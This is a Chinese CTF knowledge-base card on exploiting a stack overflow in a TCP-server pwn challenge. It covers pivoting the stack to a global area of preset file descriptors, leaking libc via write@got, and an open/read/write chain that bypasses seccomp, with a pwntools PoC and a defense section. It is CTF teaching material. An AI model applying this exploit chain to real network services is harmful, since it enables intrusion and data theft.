---
id: ctf-pwn-tcp-server-fake-fd-gift-stack-pivot-orw
title: TCP 服务型栈溢出：栈迁移到预置 fd 的 gift 全局区，复用套接字描述符泄 libc 后 ORW 读 flag
type: scenario
domain: ctf
path: ctf/pwn
technique: tcp-server-fake-fd-global-stack-pivot-orw
tags:
- ctf
- pwn
- socket
- stack-pivot
- seccomp
- orw
- fake-fd
- amd64
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1082
  verified_at: '2026-12-12T17:46:19+08:00'
  notes: 已对照原文与全部21张图核对：图19确认socket/bind(0.0.0.0:9999)/listen/accept/fork+handler(fd)服务模型；图23/26确认read调用点0x40140F处fd来自[rbp+fd]、长度0x60；图27确认write调用点0x4013A4；图24/25确认gift区(0x404100)预置4..9且可作假fd；图17确认seccomp KILL execve(0x3b)/execveat(0x142)需ORW；图29为ORW读flag输出回显，链打通。栈迁移0x50+gift+0x54+read_site、write泄GOT、二次read与ORW与原文exp一致。无比赛名与URL泄漏字段；affected_versions不适用；与既有BSS-pivot分块ORW卡及HTTP-POST-CSU-ORW卡机制不同判new成立。未验证点：未在本机复跑。
url: /docs/ctf/pwn/ctf-pwn-tcp-server-fake-fd-gift-stack-pivot-orw/
draft: false
kb_aliases:
- socket fd 栈迁移
- gift 伪造描述符
- accept/fork handler pwn
- seccomp ORW
- TCP 服务型 pwn
- 全局区预置 fd
---

## 一句话结论

程序是监听 `0.0.0.0:9999` 的 TCP 服务，`accept` 后 `fork` 子进程执行 `handler(fd)`，其中 `char buf[N]; read(fd, buf, 0x60)` 可栈溢出；由于 `read`/`write` 的描述符来自栈上变量，直接 ROP 调 `read`/`write` 会用错 fd，攻击者先把 saved rbp/返回地址改成全局 `gift` 区（预置 4..9 等 fd 值）与 `read` 调用点，栈迁移后用 gift 中预置的 `4` 号 fd 从同一套接字读入第二阶段，随后 `write(write@got)` 泄 libc、再次 read 布置 ORW（seccomp 只杀 execve/execveat）读 flag。

## 原理

- **服务模型**：程序依次 `socket`、`bind(0.0.0.0:9999)`、`listen`、`accept`，每接受一个连接 `fork` 子进程调用 `handler(v8)`，结束后 `close(fd)`、`exit`；程序本身就是服务端，本地运行后需用 `nc 0.0.0.0 9999` 连接交互，gdb 调试也要先启动程序再连 `0.0.0.0:9999` 发送输入。
- **handler 的溢出**：`handler` 内 `read(fd, buf, 0x60)` 把最多 0x60 字节读到栈缓冲区，`leave; ret` 可被覆盖；`fd` 是参数/栈变量，`write` 同样使用该 fd。
- **为什么不能直接 ROP 到 read/write**：`read`/`write` 的 fd 在壳层里来自 `[rbp+fd]`（handler 的栈帧）而不是常规的 0/1；返回后原栈帧失效，直接布置 ROP 会从错误的 fd 读写。
- **gift 全局区与假栈帧**：`.bss` 中的 `gift`（如 `0x404100`）被程序预置了 `4,5,6,7,8,9` 等值；把 saved rbp 改成 `gift + 0x54`、返回地址改成 `handler` 的 `read` 调用点（如 `0x40140F`），`leave; ret` 后新栈帧的 `[rbp+fd]` 正好读到 `4`（accept 返回的 socket fd），于是第二阶段 `read(4, ...)` 能从同一连接继续读入攻击者数据。
- **泄 libc 与 ORW**：第二阶段用 `pop rsi; pop r15; ret` 把 `rsi` 设为 `write@got`，调用 `write` 把 GOT 内容写回客户端泄 libc；再用 read 把第三阶段读到 gift 区并再次栈迁移，布置 `open/read/write` 的 ORW 链。seccomp 规则只将 `execve`（0x3b）与 `execveat`（0x142）设为 KILL，其余默认 ALLOW，因此必须走 ORW 读 flag。
- **为什么可行**：全局 gift 区提供可预测的假栈帧与合法 fd；程序非 PIE（0x404100、0x40140F 固定）；多次 read 与栈迁移让攻击者在同一连接上分阶段投放数据，绕开一次 read 0x60 的长度限制。

## 触发条件

- 目标为监听 TCP 端口的 pwn 服务，`accept` 后子进程用 `read(fd, buf, len)` 处理连接，存在栈溢出。
- 二进制非 PIE（或全局区/调用点可预测），存在预置了 fd 值（如 4..9）的全局数组/缓冲区可供伪造栈帧。
- 程序开启 seccomp 禁止 `execve`/`execveat`，但允许 `open/read/write`，需要 ORW。
- 攻击者能连接服务并保持同一 socket 进行多阶段读写。

## 利用步骤

1. 启动服务并连接，确认 banner 与 `handler` 的 read 长度；用 gdb 确认缓冲区到 saved rbp/返回地址的偏移（原文 `0x50`）、`read` 调用点（`0x40140F`）、`write` 调用点（`0x4013A4`）与 gift 全局区地址（`0x404100`）。
2. 发送第一阶段：`b'a' * 0x50 + p64(gift + 0x54) + p64(read_call_site)`；`leave; ret` 后 rbp 指向 gift，`[rbp+fd]` 取到预置的 4，程序再次从 socket 读入。
3. 发送第二阶段：用 `pop rsi; pop r15; ret` 设置 `rsi = write@got`，布置 `write` 调用把 GOT 泄露回客户端；随后布置再次 read 与栈迁移，为第三阶段留空间。
4. 解析泄露的 `write` 地址得到 libc 基址，计算 `open/read/write` 与 gadget；发送第三阶段 ORW 链：`open("flag")`、`read(fd, buf, n)`、`write(4, buf, n)`。
5. 从同一连接读取 flag；若多次栈迁移中的 rbp 值不对，按 gdb 逐步跟进调整。

## PoC

```python
# 仅示意；偏移、gadget 与 gift 地址按目标环境调整
gift = 0x404100
read_site = 0x40140F
write_site = 0x4013A4
rsi_r15 = 0x401711
leave_ret = 0x4013CB

pd1 = b'a' * 0x50 + p64(gift + 0x54) + p64(read_site)
io.sendafter('Good luck.\n', pd1)

pd2 = p32(0) + p64(rsi_r15) + p64(write_got) + p64(0)
pd2 += p64(0x40135D) + p64(gift + 0x38)      # 布置下一次 leave;ret
pd2 += p64(write_site)                        # write 泄 libc
pd2 += p64(gift + 0x54) + p64(read_site)      # 再次 read
pd2 += p64(4) + p32(0) + p64(gift) + p64(leave_ret)
io.send(pd2)
write_addr = u64(io.recv(6).ljust(8, b'\x00'))
libc_base = write_addr - libc.symbols['write']

# 第三阶段：open/read/write ORW（gadgets 由 libc 计算）
io.sendline(open_read_write_chain)
io.interactive()
```

说明：原文使用 `p32(0)` 构造 fd 参数、`0x50` 为缓冲区到 saved rbp 的偏移；gift 区预置值来自程序自身（`4,5,6,7,8,9`），不同题目需在 gdb 中确认 `[rbp+fd]` 对应的偏移。

## 变体与关联

- 变体：若预置 fd 不在 `.bss`，可在栈上或可写段寻找其他「4/5/6…」值作为假 fd；也可以用一次 read 把 fd 值写进可控区再迁移。
- 变体：seccomp 允许 `sendfile` 时，ORW 可简化为 `open` + `sendfile`；若只禁 `execve`，也可尝试 `execveat` 或其他 exec 变体（需具体规则）。
- 关联：通用栈迁移 + 格式化泄露见 [[ctf-pwn-offbynull-stack-migration-format-leak-ret2libc]]；ORW 沙箱利用见 [[ctf-pwn-http-post-memcpy-overflow-csu-gadget-orw]]、[[ctf-pwn-offbyone-tcache-stdout-leak-mprotect-orw-sandbox]]；HTTP 服务型 pwn 见 [[ctf-pwn-http-api-delete-size-uaf-freehook-setcontext-orw]]。
- 边界：gift 区没有被预置 fd、socket fd 不是 4、seccomp 规则连 `open` 也禁、或栈迁移中途 rbp 被破坏时，链会失败。

## 检测与防御

- 代码审计：检查 `handler(fd)` 中 `read(fd, buf, len)` 的长度与缓冲区大小；确认 `read/write` 的 fd 来源，避免栈上 fd 与 ROP 布局耦合。
- 加固：对套接字服务开启 PIE/ASLR/canary，限制单次 read 长度，使用 `recv` 循环并对长度做上界校验；seccomp 白名单应同时限制 `open/read/write` 等 ORW 所需系统调用。
- 运行时：监控服务进程在异常栈迁移后连续 read/write 的行为、以及向客户端回写 GOT/内存内容的流量。
